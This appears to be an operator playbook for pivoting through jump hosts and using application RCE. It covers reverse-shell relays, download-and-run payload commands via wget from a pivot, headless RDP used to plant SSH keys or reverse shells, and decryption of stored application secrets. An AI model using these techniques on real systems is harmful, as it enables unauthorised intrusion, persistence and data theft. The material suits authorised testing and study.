# Pivot Hosts and Application RCE as a Channel

Use when the operator's network is one hop away from the target, the interesting segment
is only reachable from a compromised jump host, or an application RCE is the only
primitive and it cannot open a normal connection back.

## 1. Establish the topology before choosing a channel

Draw three zones explicitly and re-check them when anything breaks:

- **Operator zone** — the attack host / VPN client address, e.g. `10.10.15.18`.
- **Pivot zone** — the first box you own, often dual-homed (`10.13.x` internal + VPN IP).
- **Target zone** — internal hosts that usually have no route back to the operator.

Direction that works is not symmetric. Verify each arrow separately with a real request
(`curl`, one HTTP GET logged server-side), never by assumption:

- operator → pivot: only the ports the edge publishes (a jump host that answers 22/3389
  will refuse `:8080`); do not plan on arbitrary inbound listeners.
- pivot → target: usually full.
- target → pivot: usually full on the internal segment.
- target → operator: usually blocked — assume it until a `curl`/`wget` proves otherwise.

Consequence: when the target cannot reach the operator, make the **pivot** the relay.
A finished, reusable shape is: target POSTs results to a listener on the pivot, the pivot
is driven by a reverse-shell relay, and the operator reads the relay's output file.

## 2. Driver loop for a shell you cannot type into

Reverse shells caught in a non-interactive harness are best driven by a file queue:

- listener accepts the connection, forwards bytes appended to `cmd.txt`, appends all
  received bytes to `out.txt`;
- issue a command by appending a line, then read `out.txt`;
- wrap every batch in `echo ===TAG===` … `echo ===ENDTAG===` so output can be sliced
  reliably when the shell echoes the command back;
- send long or quote-heavy commands as a downloaded script, not as a typed one-liner.

Keeps working across reconnects and avoids terminal-mode corruption on quoted arguments.

## 3. Application RCE as a command executor

Many app-level RCE primitives (object/config injection, template eval, deserialization)
run a string through argv splitting, not through `sh -c`. Detect the difference cheaply:

- `prog arg` works → argv-style; `$(...)`, pipes, `>` redirections are passed literally.
- `bash -c 'cmd'` / `bash -c "cmd"` works → quoting is honoured, but complex pipelines
  may still be split; keep the inner command free of pipes when it must be reliable.

Reliable pattern when a shell is needed:

1. host the payload on the pivot (`python3 -m http.server` or a tiny GET/POST handler);
2. on the target: `wget -q -O /dev/shm/<name>.sh http://<pivot>:<port>/<name>.sh`;
3. run it: `sh /dev/shm/<name>.sh`;
4. have the script POST its output back to the pivot.

Write scratch files to `/dev/shm`, not `/tmp`: services with `PrivateTmp=true` <!-- no-tmp: ok — explains why /tmp is the wrong choice for shared scratch -->
(php-fpm, some systemd units) give each worker a private `/tmp`, so a file written by one <!-- no-tmp: ok — explains why /tmp is the wrong choice for shared scratch -->
request is missing in the next. `/dev/shm` is shared and survives across requests.

Expect the execution endpoint to return HTTP 500 *after* the command ran (the app throws
while unwinding). Treat “500 but the callback arrived” as success and judge RCE only by
side effects you can observe (callback hit, file written, token echoed).

## 4. Headless GUI sessions (RDP)

When the only way in is a graphical remote session and no display exists:

```
Xvfb :99 -screen 0 1600x900x24 &
DISPLAY=:99 xfreerdp /v:<host> /u:<user> /p:<pass> /cert:ignore /size:1600x900 &
xdotool search --name FreeRDP          # window id, changes if the client reconnects
xdotool windowfocus <id>; xdotool type --window <id> --delay 30 '<command>'; xdotool key --window <id> Return
DISPLAY=:99 import -window root shot.png   # verify with vision, not by guessing
```

Do not drive the task through screenshots. Use the first session only to bootstrap a
persistent channel (add an SSH key, download and run a reverse-shell script, install a
pivot); then work through that channel. Re-read the window id every time the client
reconnects — a stale id yields `BadWindow` and silently drops the keystrokes.

## 5. Stored-secret decryption

Read the application's own consumer of the value before touching key derivations (see
O4b). Practical checklist when the call site is available and the app can bootstrap
its own runtime:

- bootstrap the framework the way its own entrypoint does (for PHP/Yii/Craft:
  `require <app>/bootstrap.php; $app = require CRAFT_VENDOR_PATH.'/craftcms/cms/bootstrap/console.php';`)
  so `Craft::$app` and the real config key are available;
- mirror the exact expression from the source, including any `base64_decode()` in front
  of the framework decrypt, which the framework then repeats internally;
- sanity-check the service with an encrypt→decrypt round trip of a known string: if the
  round trip works, the key and service are fine and the stored value carries extra
  layers or a different key.

## 6. Reporting a channel

Record per hop: source, destination, port, protocol, and the exact command that proved it.
A reader must be able to rebuild the relay from the report alone.
